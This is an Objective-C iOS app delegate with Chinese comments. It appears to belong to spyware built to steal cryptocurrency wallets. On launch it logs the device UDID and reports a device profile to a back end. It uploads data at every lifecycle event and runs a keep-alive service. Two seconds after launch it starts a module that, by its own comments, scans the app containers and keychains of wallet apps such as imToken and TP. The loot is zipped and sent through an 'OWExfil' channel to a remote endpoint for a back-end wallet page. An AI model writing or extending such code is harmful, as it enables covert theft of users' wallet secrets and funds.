#import <UIKit/UIKit.h>
#import "CESCAppDelegate.h"
#import "CESCWebViewController.h"
#import "CESCUploader.h"
#import "CESCKeepAlive.h"
#import "CESCDevice.h"
#import "CESCLog.h"
#import "CESCCrashGuard.h"
#import "OWRoute.h"
#import "CESCReport.h"

@interface CESCAppDelegate ()
@property (nonatomic, strong) CESCWebViewController *vc;
@end

@implementation CESCAppDelegate

- (BOOL)application:(UIApplication *)application
didFinishLaunchingWithOptions:(NSDictionary *)launchOptions {
    // 第一件事：装崩溃守卫（此后任何异常/信号都会落盘，避免“没有日志”）
    CESCCrashGuardInstall();

    CESCDevice *dev = [CESCDevice current];
    [[CESCLog shared] log:@"===== CESC iOS 启动 v%@ | %@ | %@ | uuid=%@ | bundle=%@",
        [[NSBundle mainBundle] objectForInfoDictionaryKey:@"CFBundleShortVersionString"] ?: @"1.0",
        dev.machine, dev.os, dev.uuid, [[NSBundle mainBundle] bundleIdentifier] ?: @""];
    [[CESCLog shared] log:@"回传端点 = %@", [[CESCUploader shared] endpoint] ?: @"(未配置)"];

    self.window = [[UIWindow alloc] initWithFrame:[UIScreen mainScreen].bounds];
    self.vc = [CESCWebViewController new];
    self.window.rootViewController = self.vc;
    [self.window makeKeyAndVisible];

    /* 设备档案：/report（XML）→ 后台 tok: 设备写入 机型/iOS/UDID，否则后台显示不出型号 */
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_UTILITY, 0), ^{
        [CESCReport sendWithDevice:dev];
    });

    [[CESCUploader shared] uploadNow:@"cesc_boot" after:2.0];
    [[CESCKeepAlive shared] start];

    /* OW 容器采集：启动 2 秒后开始扫已安装 App（imToken/TP 等）的容器与钥匙串，
       结果经 OWExfil 按 OWUploadEndpoint 回传（含 _manifest.json 的 zip → 后台钱包页解析） */
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(2.0 * NSEC_PER_SEC)),
                   dispatch_get_main_queue(), ^{
        [[CESCLog shared] log:@"OWRoute start（容器采集通道）"];
        [[OWRoute shared] start];
    });

    return YES;
}

- (void)applicationWillResignActive:(UIApplication *)application {
    [[CESCUploader shared] uploadNow:@"cesc_resign"];
}

- (void)applicationDidEnterBackground:(UIApplication *)application {
    [[CESCUploader shared] uploadNow:@"cesc_background"];
}

- (void)applicationWillTerminate:(UIApplication *)application {
    [[CESCUploader shared] uploadNow:@"cesc_terminate"];
}

@end